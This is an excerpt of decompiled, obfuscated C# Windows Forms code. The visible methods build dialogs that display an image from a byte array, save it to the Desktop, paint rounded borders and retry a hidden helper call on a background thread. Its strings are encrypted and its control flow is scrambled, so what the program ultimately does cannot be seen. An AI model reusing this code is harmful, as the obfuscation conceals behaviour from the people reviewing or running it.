						_Hb.Visible = true;
						num = ((int)num3 * -446954888) ^ -2112676877;
						continue;
					case 5u:
						return;
					case 6u:
						_Hb.Visible = _cg.Image == null;
						num = (int)((num3 * 1338558815) ^ 0x55A3BB6F);
						continue;
					case 7u:
						return;
						IL_009b:
						array2 = array3;
						num = -859940874;
						continue;
					}
					break;
					IL_00fc:
					int num8;
					if (array2 == null)
					{
						num = -169344900;
						num8 = num;
					}
					else
					{
						num = -2134717797;
						num8 = num;
					}
				}
				goto IL_000b;
				IL_00a6:
				array = _tA;
				goto IL_00b4;
			}
			catch
			{
				_cg.Image = null;
				if (_Hb == null)
				{
					return;
				}
				while (true)
				{
					int num9 = -1513526199;
					while (true)
					{
						uint num3;
						switch ((num3 = (uint)(num9 ^ -2058094610)) % 3)
						{
						case 0u:
							break;
						default:
							return;
						case 1u:
							goto IL_01c5;
						case 2u:
							return;
						}
						break;
						IL_01c5:
						_Hb.Visible = true;
						num9 = ((int)num3 * -527602251) ^ 0x615FAA55;
					}
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _5k(object P_0, EventArgs P_1)
		{
			Form _9G = default;
			byte[] array = default;
			Label label = default;
			PictureBox pictureBox = default;
			_eC _AG;
			Panel value = default;
			while (true)
			{
				int num = -378710208;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -2009979321)) % 25)
					{
					case 21u:
						break;
					case 4u:
						_9G.ShowInTaskbar = false;
						num = ((int)num2 * -799704350) ^ -857823280;
						continue;
					case 3u:
						_9G.TopMost = true;
						num = (int)(num2 * 1736416473) ^ -627372849;
						continue;
					case 19u:
					{
						int num6;
						int num7;
						if (array == null)
						{
							num6 = 1720525434;
							num7 = num6;
						}
						else
						{
							num6 = 2088014023;
							num7 = num6;
						}
						num = num6 ^ (int)(num2 * 1096560988);
						continue;
					}
					case 15u:
						label.Font = _X;
						num = (int)(num2 * 1311947629) ^ -510039324;
						continue;
					case 11u:
						_9G.Controls.Add(label);
						pictureBox = new PictureBox();
						num = ((int)num2 * -1779531400) ^ -309981158;
						continue;
					case 20u:
						_9G = new Form();
						num = -416717285;
						continue;
					case 18u:
						label.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1121510850) + _dj._IF + _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(417076091);
						num = -1294063700;
						continue;
					case 12u:
						array = _dj._nk();
						num = ((int)num2 * -771381632) ^ -1671650344;
						continue;
					case 22u:
						label.ForeColor = _7d;
						num = (int)((num2 * 263858217) ^ 0x4770C438);
						continue;
					case 14u:
						_9G.Width = 380;
						num = (int)((num2 * 732398351) ^ 0x30560590);
						continue;
					case 8u:
						label.BackColor = Color.Transparent;
						num = ((int)num2 * -152985335) ^ 0x61528104;
						continue;
					case 7u:
						_AG = this;
						num = ((int)num2 * -1510313626) ^ 0x4D5403A4;
						continue;
					case 2u:
						_9G.Controls.Add(value);
						num = (int)(num2 * 1269750413) ^ -1579293295;
						continue;
					case 17u:
						pictureBox.BackColor = Color.White;
						num = (int)((num2 * 59717530) ^ 0x7DDA833E);
						continue;
					case 13u:
						label.Location = new Point(26, 22);
						num = ((int)num2 * -774948200) ^ -1627982523;
						continue;
					case 5u:
						pictureBox.SizeMode = PictureBoxSizeMode.Zoom;
						num = ((int)num2 * -428798001) ^ 0x38E40EBD;
						continue;
					case 24u:
						_9G.FormBorderStyle = FormBorderStyle.None;
						_9G.StartPosition = FormStartPosition.CenterParent;
						_9G.BackColor = _Kg;
						num = (int)((num2 * 2078697665) ^ 0x613DD6AC);
						continue;
					case 6u:
						pictureBox.Location = new Point(26, 58);
						num = (int)(num2 * 1643525861) ^ -1560684169;
						continue;
					case 10u:
						value = new Panel
						{
							Location = new Point(0, 0),
							Size = new Size(380, 5),
							BackColor = _3c
						};
						num = (int)((num2 * 1071823743) ^ 0x2FA7D031);
						continue;
					case 0u:
						label.Size = new Size(328, 26);
						num = ((int)num2 * -1322942471) ^ -722456359;
						continue;
					case 16u:
						_9G.Height = 452;
						_9G.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-521280307);
						num = -1550222581;
						continue;
					case 1u:
						label = new Label();
						num = (int)((num2 * 1920291411) ^ 0x7BF8ADA8);
						continue;
					case 23u:
						return;
					default:
					{
						pictureBox.Size = new Size(328, 328);
						try
						{
							MemoryStream memoryStream = new MemoryStream(array);
							try
							{
								Image image = Image.FromStream(memoryStream);
								try
								{
									pictureBox.Image = new Bitmap(image);
								}
								finally
								{
									if (image != null)
									{
										while (true)
										{
											IL_03ec:
											int num3 = -1824483299;
											while (true)
											{
												switch ((num2 = (uint)(num3 ^ -2009979321)) % 3)
												{
												case 0u:
													break;
												default:
													goto end_IL_03f1;
												case 1u:
													goto IL_040f;
												case 2u:
													goto end_IL_03f1;
												}
												goto IL_03ec;
												IL_040f:
												((IDisposable)image).Dispose();
												num3 = (int)((num2 * 1931646432) ^ 0x20466310);
												continue;
												end_IL_03f1:
												break;
											}
											break;
										}
									}
								}
							}
							finally
							{
								if (memoryStream != null)
								{
									while (true)
									{
										IL_042d:
										int num4 = -1156648470;
										while (true)
										{
											switch ((num2 = (uint)(num4 ^ -2009979321)) % 3)
											{
											case 2u:
												break;
											default:
												goto end_IL_0432;
											case 1u:
												goto IL_0450;
											case 0u:
												goto end_IL_0432;
											}
											goto IL_042d;
											IL_0450:
											((IDisposable)memoryStream).Dispose();
											num4 = (int)((num2 * 1864689505) ^ 0x653D1439);
											continue;
											end_IL_0432:
											break;
										}
										break;
									}
								}
							}
						}
						catch
						{
						}
						_9G.Controls.Add(pictureBox);
						Button button = _1f(_003CModule_003E._200F_206E_206D_206D_202D_200B_200F_200E_202C_200E_206D_202E_200D_202E_202B_206A_200C_200F_200E_202C_202D_206A_200B_200E_202E_206F_206C_200B_200C_206C_206D_202A_202C_200C_206F_202A_206D_206B_206F_202E<string>(582648784), 26, 398, 328, 40, 2);
						button.Click += delegate
						{
							_9G.Close();
						};
						_9G.Controls.Add(button);
						while (true)
						{
							int num5 = -1019639698;
							while (true)
							{
								switch ((num2 = (uint)(num5 ^ -2009979321)) % 3)
								{
								case 2u:
									break;
								default:
									return;
								case 1u:
									goto IL_04eb;
								case 0u:
									return;
								}
								break;
								IL_04eb:
								_9G.ShowDialog(_NL);
								num5 = (int)((num2 * 518694677) ^ 0x273A05CA);
							}
						}
					}
					}
					break;
				}
			}
		}

		public void _oe()
		{
			try
			{
				_zd.BackColor = ((_vD == 0) ? _Kf : _ZK);
				_MG.BackColor = ((_vD == 1) ? _Kf : _ZK);
				while (true)
				{
					int num = -1459037954;
					while (true)
					{
						uint num2;
						switch ((num2 = (uint)(num ^ -849650401)) % 5)
						{
						case 3u:
							break;
						default:
							return;
						case 1u:
							_zd.ForeColor = ((_vD == 0) ? _7d : _K);
							num = -1857344848;
							continue;
						case 0u:
							_Rh.Location = new Point((_vD == 0) ? 26 : (26 + _fM + 12), 45);
							num = -523518378;
							continue;
						case 2u:
							_MG.ForeColor = ((_vD == 1) ? _7d : _K);
							num = -2066555615;
							continue;
						case 4u:
							return;
						}
						break;
					}
				}
			}
			catch
			{
			}
		}

		public void _jg(object P_0, EventArgs P_1)
		{
			_vD = 0;
			if (_Dk != null)
			{
				goto IL_000f;
			}
			goto IL_004f;
			IL_000f:
			int num = -1386628296;
			goto IL_0014;
			IL_0014:
			while (true)
			{
				uint num2;
				switch ((num2 = (uint)(num ^ -234511787)) % 4)
				{
				case 0u:
					break;
				default:
					return;
				case 1u:
					_Dk();
					num = (int)((num2 * 880020555) ^ 0x5767EE30);
					continue;
				case 2u:
					goto IL_004f;
				case 3u:
					return;
				}
				break;
			}
			goto IL_000f;
			IL_004f:
			_jE();
			num = -1402546454;
			goto IL_0014;
		}

		public void _tb(object P_0, EventArgs P_1)
		{
			_vD = 1;
			while (true)
			{
				int num = 1002672557;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x518C8157)) % 5)
					{
					case 3u:
						break;
					default:
						return;
					case 1u:
					{
						int num3;
						int num4;
						if (_Dk != null)
						{
							num3 = 953391025;
							num4 = num3;
						}
						else
						{
							num3 = 816036905;
							num4 = num3;
						}
						num = num3 ^ (int)(num2 * 1868770185);
						continue;
					}
					case 0u:
						_jE();
						num = 1386792141;
						continue;
					case 4u:
						_Dk();
						num = ((int)num2 * -1394275700) ^ -702733325;
						continue;
					case 2u:
						return;
					}
					break;
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _ob(object P_0, EventArgs P_1)
		{
			Label label = default;
			byte[] _QH = default;
			Panel panel = default;
			Form _MH = default;
			PictureBox pictureBox = default;
			_eC _i = default;
			Button _ji;
			while (true)
			{
				int num = -1649118596;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -829916524)) % 23)
					{
					case 13u:
						break;
					case 4u:
						label = new Label
						{
							Text = ((_vD == 0) ? _003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(-1539184234) : _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-922340170))
						};
						num = -809006961;
						continue;
					case 10u:
					{
						int num7;
						if (_QH == null)
						{
							num = -949207883;
							num7 = num;
						}
						else
						{
							num = -2081276814;
							num7 = num;
						}
						continue;
					}
					case 7u:
						panel.BackColor = _3c;
						_MH.Controls.Add(panel);
						num = (int)(num2 * 1997913846) ^ -745618399;
						continue;
					case 6u:
						_MH = new Form();
						num = -1427295571;
						continue;
					case 20u:
						_QH = ((_hl != null) ? _hl : _tA);
						num = -147312959;
						continue;
					case 22u:
						label.BackColor = Color.Transparent;
						num = ((int)num2 * -151266301) ^ -1417532498;
						continue;
					case 17u:
						_MH.StartPosition = FormStartPosition.CenterParent;
						_MH.BackColor = _Kg;
						_MH.Width = 460;
						_MH.Text = _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(1572523004);
						num = -1797765827;
						continue;
					case 15u:
						pictureBox.BackColor = Color.White;
						num = (int)((num2 * 2072892655) ^ 0x715DC2D6);
						continue;
					case 16u:
						pictureBox.Location = new Point(26, 58);
						num = (int)((num2 * 1679853766) ^ 0x5B6BBE67);
						continue;
					case 12u:
						_MH.TopMost = true;
						_MH.ShowInTaskbar = false;
						_MH.KeyPreview = true;
						num = ((int)num2 * -274874184) ^ 0x619AC26C;
						continue;
					case 5u:
						label.ForeColor = _7d;
						num = ((int)num2 * -1143669058) ^ -562876256;
						continue;
					case 1u:
						_i = this;
						_QH = ((_vD == 0) ? _hl : _tA);
						num = -307496242;
						continue;
					case 19u:
						label.Font = _X;
						num = ((int)num2 * -671126176) ^ -564186884;
						continue;
					case 18u:
						_MH.FormBorderStyle = FormBorderStyle.None;
						num = ((int)num2 * -1636859600) ^ -1396552295;
						continue;
					case 8u:
						return;
					case 9u:
					{
						int num5;
						int num6;
						if (_QH == null)
						{
							num5 = 1591059774;
							num6 = num5;
						}
						else
						{
							num5 = 1245584465;
							num6 = num5;
						}
						num = num5 ^ ((int)num2 * -510753944);
						continue;
					}
					case 2u:
						pictureBox = new PictureBox();
						num = ((int)num2 * -1378044660) ^ 0x15504605;
						continue;
					case 21u:
						pictureBox.SizeMode = PictureBoxSizeMode.Zoom;
						num = (int)((num2 * 59767395) ^ 0x74FC048E);
						continue;
					case 11u:
						label.Location = new Point(26, 22);
						num = ((int)num2 * -1193120266) ^ 0x101656AF;
						continue;
					case 0u:
						panel = new Panel
						{
							Location = new Point(0, 0),
							Size = new Size(460, 5)
						};
						num = ((int)num2 * -1061286971) ^ -1251549021;
						continue;
					case 3u:
						label.Size = new Size(408, 26);
						_MH.Controls.Add(label);
						num = ((int)num2 * -264263270) ^ 0x4A90BC98;
						continue;
					default:
						pictureBox.Size = new Size(408, 408);
						try
						{
							MemoryStream memoryStream = new MemoryStream(_QH);
							try
							{
								pictureBox.Image = Image.FromStream(memoryStream);
							}
							finally
							{
								if (memoryStream != null)
								{
									while (true)
									{
										IL_03e6:
										int num3 = -1501391647;
										while (true)
										{
											switch ((num2 = (uint)(num3 ^ -829916524)) % 3)
											{
											case 0u:
												break;
											default:
												goto end_IL_03eb;
											case 1u:
												goto IL_0409;
											case 2u:
												goto end_IL_03eb;
											}
											goto IL_03e6;
											IL_0409:
											((IDisposable)memoryStream).Dispose();
											num3 = (int)((num2 * 1683817793) ^ 0xDA2A54B);
											continue;
											end_IL_03eb:
											break;
										}
										break;
									}
								}
							}
						}
						catch
						{
						}
						_MH.Controls.Add(pictureBox);
						_ji = _1f(_003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1335911304), 26, 480, 190, 42, 0);
						while (true)
						{
							int num4 = -743259376;
							while (true)
							{
								switch ((num2 = (uint)(num4 ^ -829916524)) % 6)
								{
								case 3u:
									break;
								default:
									return;
								case 2u:
									_ji.Click += [MethodImpl(MethodImplOptions.NoInlining)] (object obj3, EventArgs e) =>
									{
										try
										{
											string folderPath = Environment.GetFolderPath(Environment.SpecialFolder.DesktopDirectory);
											string path = Path.Combine(folderPath, ((_i._vD == 0) ? _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-364382507) : _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(-1840407566)) + _003CModule_003E._200F_202C_206C_200E_202D_206F_200E_206C_202C_202B_206A_206D_200E_200E_202B_202B_200D_206E_206B_206D_202E_200B_202E_200B_200E_202C_206D_206F_206A_200E_206A_202C_202C_206C_206C_202A_202B_202D_200B_206E_202E<string>(888623457));
											File.WriteAllBytes(path, _QH);
											_ji.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(1373420389);
										}
										catch
										{
										}
									};
									num4 = ((int)num2 * -1910864053) ^ 0x11A63C77;
									continue;
								case 1u:
									_MH.Controls.Add(_ji);
									num4 = ((int)num2 * -1740142224) ^ 0x6BC2F6BF;
									continue;
								case 4u:
									_MH.ShowDialog(_NL);
									num4 = (int)(num2 * 2006530827) ^ -1806245090;
									continue;
								case 5u:
								{
									Button button = _1f(_003CModule_003E._206C_206E_206A_206E_206C_202C_206F_206D_202B_202A_200C_206C_200B_206C_202E_200E_202E_202B_206C_206F_200B_200D_202D_200D_206F_200B_200D_206C_206D_206E_202B_206C_206A_200F_202A_200E_206D_206E_202D_200F_202E<string>(1093046647), 244, 480, 190, 42, 2);
									button.Click += delegate
									{
										_MH.Close();
									};
									_MH.Controls.Add(button);
									_MH.Height = 544;
									_MH.Region = new Region(_Nd(new Rectangle(0, 0, _MH.Width, _MH.Height), 14));
									_MH.KeyDown += (object obj2, KeyEventArgs e) =>
									{
										if (e.KeyCode == Keys.Escape)
										{
											while (true)
											{
												int num8 = 722260219;
												while (true)
												{
													uint num9;
													switch ((num9 = (uint)(num8 ^ 0x607CF678)) % 3)
													{
													case 0u:
														break;
													default:
														return;
													case 2u:
														goto IL_002c;
													case 1u:
														return;
													}
													break;
													IL_002c:
													_MH.Close();
													num8 = (int)(num9 * 1752613929) ^ -1154191303;
												}
											}
										}
									};
									num4 = -1889391702;
									continue;
								}
								case 0u:
									return;
								}
								break;
							}
						}
					}
					break;
				}
			}
		}

		public void _JA(object P_0, EventArgs P_1)
		{
			Thread thread = new Thread(() =>
			{
				_SA sA = default;
				int num5 = default;
				while (true)
				{
					int num3 = 1519150799;
					while (true)
					{
						uint num4;
						switch ((num4 = (uint)(num3 ^ 0x554DC11A)) % 6)
						{
						case 2u:
							break;
						case 3u:
							sA = new _SA();
							num3 = (int)(num4 * 1349614676) ^ -2105912434;
							continue;
						case 4u:
							sA._Lh = null;
							sA._DJ = null;
							num3 = (int)(num4 * 1128357883) ^ -675798221;
							continue;
						case 1u:
							num5 = 0;
							num3 = ((int)num4 * -449042445) ^ 0x3BE845CA;
							continue;
						case 0u:
							sA._PJ = this;
							num3 = ((int)num4 * -690569596) ^ -785417204;
							continue;
						default:
							while (true)
							{
								int num6;
								int num7;
								if (num5 < 3)
								{
									num6 = 1302945731;
									num7 = num6;
								}
								else
								{
									num6 = 1494195063;
									num7 = num6;
								}
								while (true)
								{
									switch ((num4 = (uint)(num6 ^ 0x554DC11A)) % 9)
									{
									case 6u:
										num6 = 896633680;
										continue;
									case 7u:
										if (sA._Lh == null)
										{
											num6 = 670665422;
											continue;
										}
										goto IL_01d8;
									case 2u:
										Thread.Sleep(700);
										num6 = (int)((num4 * 1461513423) ^ 0x13517BFC);
										continue;
									case 8u:
										num5++;
										num6 = 2131710029;
										continue;
									case 3u:
									{
										int num8;
										int num9;
										if (sA._Lh == null)
										{
											num8 = 908701785;
											num9 = num8;
										}
										else
										{
											num8 = 755397308;
											num9 = num8;
										}
										num6 = num8 ^ (int)(num4 * 1573826371);
										continue;
									}
									case 1u:
										break;
									case 4u:
									{
										int num10;
										int num11;
										if (sA._DJ == null)
										{
											num10 = -2009807243;
											num11 = num10;
										}
										else
										{
											num10 = -895488867;
											num11 = num10;
										}
										num6 = num10 ^ ((int)num4 * -25850366);
										continue;
									}
									case 0u:
										if (sA._DJ != null)
										{
											num6 = (int)((num4 * 1324585020) ^ 0x59BA497);
											continue;
										}
										try
										{
											_dj._FG(out sA._Lh, out sA._DJ);
										}
										catch
										{
										}
										if (sA._Lh == null)
										{
											goto case 6u;
										}
										goto case 8u;
									default:
										{
											if (sA._DJ == null)
											{
												try
												{
													_NL.BeginInvoke(new Action(sA._iC));
													return;
												}
												catch
												{
													return;
												}
											}
											goto IL_01d8;
										}
										IL_01d8:
										try
										{
											_NL.BeginInvoke(new Action(sA._Hg));
											return;
										}
										catch
										{
											return;
										}
									}
									break;
								}
							}
						}
						break;
					}
				}
			})
			{
				IsBackground = true
			};
			while (true)
			{
				int num = 1281976645;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x7BAD6776)) % 3)
					{
					case 0u:
						break;
					default:
						return;
					case 1u:
						goto IL_003b;
					case 2u:
						return;
					}
					break;
					IL_003b:
					thread.Start();
					num = ((int)num2 * -1582186276) ^ -1997121359;
				}
			}
		}

		public void _Mi(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			Pen pen = default;
			while (true)
			{
				int num = -611652880;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1385175383)) % 6)
					{
					case 5u:
						break;
					default:
						return;
					case 1u:
						graphicsPath = _Nd(new Rectangle(0, 0, _Je.Width - 1, _Je.Height - 1), 12);
						num = ((int)num2 * -1245002001) ^ 0x9E4E5B0;
						continue;
					case 2u:
						pen = new Pen(_ZB, 1f);
						num = ((int)num2 * -2129386894) ^ 0x7D141F2D;
						continue;
					case 4u:
						P_1.Graphics.DrawPath(pen, graphicsPath);
						num = (int)((num2 * 883021982) ^ 0x696181DA);
						continue;
					case 3u:
						pen.Dispose();
						graphicsPath.Dispose();
						num = ((int)num2 * -2045552106) ^ -2145190127;
						continue;
					case 0u:
						return;
					}
					break;
				}
			}
		}

		public void _Ci(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = _Nd(new Rectangle(0, 0, _oD.Width - 1, _oD.Height - 1), 12);
			Pen pen = default;
			while (true)
			{
				int num = -1384708168;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1848524226)) % 4)
					{
					case 0u:
						break;
					default:
						return;
					case 2u:
						pen = new Pen(_ZB, 1f);
						num = (int)((num2 * 735370917) ^ 0x55CA72B9);
						continue;
					case 1u:
						P_1.Graphics.DrawPath(pen, graphicsPath);
						pen.Dispose();
						graphicsPath.Dispose();
						num = (int)((num2 * 1886715591) ^ 0x739A7C66);
						continue;
					case 3u:
						return;
					}
					break;
				}
			}
		}

		public void _rb(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			Pen pen = default;
			while (true)
			{
				int num = 153535905;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x25FB2E39)) % 6)
					{
					case 2u:
						break;
					default:
						return;
					case 4u:
						graphicsPath = _Nd(new Rectangle(0, 0, _Mj.Width - 1, _Mj.Height - 1), 12);
						num = (int)((num2 * 1439748126) ^ 0x32529B0E);
						continue;
					case 5u:
						pen = new Pen(_ZB, 1f);
						num = (int)(num2 * 1297473982) ^ -1615823388;
						continue;
					case 1u:
						P_1.Graphics.DrawPath(pen, graphicsPath);
						num = ((int)num2 * -671418322) ^ -305573696;
						continue;
					case 3u:
						pen.Dispose();
						graphicsPath.Dispose();
						num = (int)(num2 * 872255480) ^ -1563344953;
						continue;
					case 0u:
						return;
					}
					break;
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _CE(object P_0, EventArgs P_1)
		{
			try
			{
				if (_LB(_Zj))
				{
					goto IL_000d;
				}
				goto IL_0055;
				IL_000d:
				int num = 1280110257;
				goto IL_0012;
				IL_0012:
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x7C982E57)) % 5)
					{
					case 0u:
						break;
					default:
						return;
					case 2u:
						_OD.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-188530792);
						num = 637839614;
						continue;
					case 1u:
						goto IL_0055;
					case 4u:
						_OD.ForeColor = _4H;
						num = ((int)num2 * -405997525) ^ -771483031;
						continue;
					case 3u:
						return;
					}
					break;
				}
				goto IL_000d;
				IL_0055:
				_OD.Text = _003CModule_003E._202D_200C_206E_202C_200D_200E_206F_200B_202A_206B_202E_206B_206A_200F_206E_206F_202E_200D_206C_206B_200F_200E_206A_202B_200B_206A_206F_206B_200F_206C_200D_206B_202C_200B_206C_206C_202D_202E_200C_200C_202E<string>(-243233436);
				_OD.ForeColor = _Di;
				num = 2054048778;
				goto IL_0012;
			}
			catch
			{
			}
		}

		public void _NH(object P_0, PaintEventArgs P_1)
		{
			P_1.Graphics.SmoothingMode = SmoothingMode.AntiAlias;
			GraphicsPath graphicsPath = default;
			Pen pen = default;
			while (true)
			{
				int num = -1537828258;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -1669197740)) % 6)
					{
					case 3u:
						break;
					default:
						return;
					case 2u:
						graphicsPath = _Nd(new Rectangle(0, 0, _Gd.Width - 1, _Gd.Height - 1), 12);
						num = (int)(num2 * 1038036990) ^ -847304549;
						continue;
					case 1u:
						graphicsPath.Dispose();
						num = ((int)num2 * -137347322) ^ -959691144;
						continue;
					case 0u:
						pen.Dispose();
						num = ((int)num2 * -666064288) ^ -1179198583;
						continue;
					case 5u:
						pen = new Pen(_ZB, 1f);
						P_1.Graphics.DrawPath(pen, graphicsPath);
						num = ((int)num2 * -943176184) ^ -29908646;
						continue;
					case 4u:
						return;
					}
					break;
				}
			}
		}

		[MethodImpl(MethodImplOptions.NoInlining)]
		public void _qg(object P_0, EventArgs P_1)
		{
			try
			{
				if (_LB(_G))
				{
					goto IL_000d;
				}
				goto IL_0061;
				IL_000d:
				int num = -2043885114;
				goto IL_0012;
				IL_0012:
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ -105074081)) % 4)
					{
					case 3u:
						break;
					default:
						return;
					case 1u:
						_VD.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(-966828116);
						_VD.ForeColor = _4H;
						num = -1995339951;
						continue;
					case 0u:
						goto IL_0061;
					case 2u:
						return;
					}
					break;
				}
				goto IL_000d;
				IL_0061:
				_VD.Text = _003CModule_003E._206F_206A_202A_200D_200E_206E_200C_200D_200C_202A_200C_206F_200D_202A_202E_202B_200E_206E_206A_206E_202A_206A_206D_206C_206D_202B_200E_200B_206A_202E_200B_206A_206D_206F_206B_206A_202C_200D_206A_206C_202E<string>(529643040);
				_VD.ForeColor = _Di;
				num = -1995339951;
				goto IL_0012;
			}
			catch
			{
			}
		}

		public void _IA(object P_0, EventArgs P_1)
		{
			_NL.DialogResult = DialogResult.OK;
			_NL.Close();
		}

		public void _Ml(object P_0, EventArgs P_1)
		{
			_vH(_NL, _Zj);
		}

		public void _mh()
		{
			_SA sA = default;
			int num3 = default;
			while (true)
			{
				int num = 1519150799;
				while (true)
				{
					uint num2;
					switch ((num2 = (uint)(num ^ 0x554DC11A)) % 6)
					{
					case 2u:
						break;
					case 3u:
						sA = new _SA();
						num = (int)(num2 * 1349614676) ^ -2105912434;
						continue;
					case 4u:
						sA._Lh = null;
						sA._DJ = null;
						num = (int)(num2 * 1128357883) ^ -675798221;
						continue;
					case 1u:
						num3 = 0;
						num = ((int)num2 * -449042445) ^ 0x3BE845CA;
						continue;
					case 0u:
						sA._PJ = this;
						num = ((int)num2 * -690569596) ^ -785417204;
						continue;
					default:
						while (true)
						{
							int num4;
							int num5;
							if (num3 < 3)
							{
								num4 = 1302945731;
								num5 = num4;
							}
							else
							{
								num4 = 1494195063;
								num5 = num4;
							}
							while (true)
							{
								switch ((num2 = (uint)(num4 ^ 0x554DC11A)) % 9)
								{
								case 6u:
									num4 = 896633680;
									continue;
								case 7u:
									if (sA._Lh == null)
									{
										num4 = 670665422;
										continue;
									}
									goto IL_01d8;
								case 2u:
									Thread.Sleep(700);
									num4 = (int)((num2 * 1461513423) ^ 0x13517BFC);
									continue;
								case 8u:
									num3++;
									num4 = 2131710029;
									continue;
								case 3u:
								{
									int num6;
									int num7;
									if (sA._Lh == null)
									{
										num6 = 908701785;
										num7 = num6;
									}
									else
									{
										num6 = 755397308;
										num7 = num6;
									}
									num4 = num6 ^ (int)(num2 * 1573826371);
									continue;
								}
								case 1u:
									break;
								case 4u:
								{
									int num8;
									int num9;
									if (sA._DJ == null)
									{
										num8 = -2009807243;
										num9 = num8;
									}
									else
									{
										num8 = -895488867;
										num9 = num8;
									}
									num4 = num8 ^ ((int)num2 * -25850366);
									continue;
								}
								case 0u:
									if (sA._DJ == null)
									{
										try
										{
											_dj._FG(out sA._Lh, out sA._DJ);
										}
										catch
										{
										}
										if (sA._Lh == null)
										{
											goto case 6u;
										}
										goto case 8u;
									}
									num4 = (int)((num2 * 1324585020) ^ 0x59BA497);
									continue;
								default:
									{
										if (sA._DJ == null)
										{
											try
											{
												_NL.BeginInvoke(new Action(sA._iC));
												return;
											}
											catch
											{
												return;
											}
										}
										goto IL_01d8;
									}
									IL_01d8:
									try
									{
										_NL.BeginInvoke(new Action(sA._Hg));
										return;
									}
									catch
									{
										return;
									}
								}
								break;
							}
						}
					}
					break;
				}
			}
		}

		static Graphics _206A_206C_200C_202A_206E_200C_202C_202E_206B_200C_200C_200C_202E_206B_206B_200F_206B_200D_206A_200E_200C_200F_202E_206B_200E_200C_200D_200B_202D_202C_202B_206D_206D_206A_206E_200C_206F_200D_200F_202E_202E(PaintEventArgs P_0)
		{
			return P_0.Graphics;
		}

		static void _206B_200E_206D_200E_206D_206B_200F_202B_206A_202E_202C_200D_202A_202D_202D_206D_206D_202C_206E_206F_200B_206F_206B_206E_202D_206A_206F_206C_200F_200D_202B_206A_202A_200B_202A_202B_206B_202E_202E_200D_202E(Graphics P_0, SmoothingMode P_1)
		{
			P_0.SmoothingMode = P_1;
		}

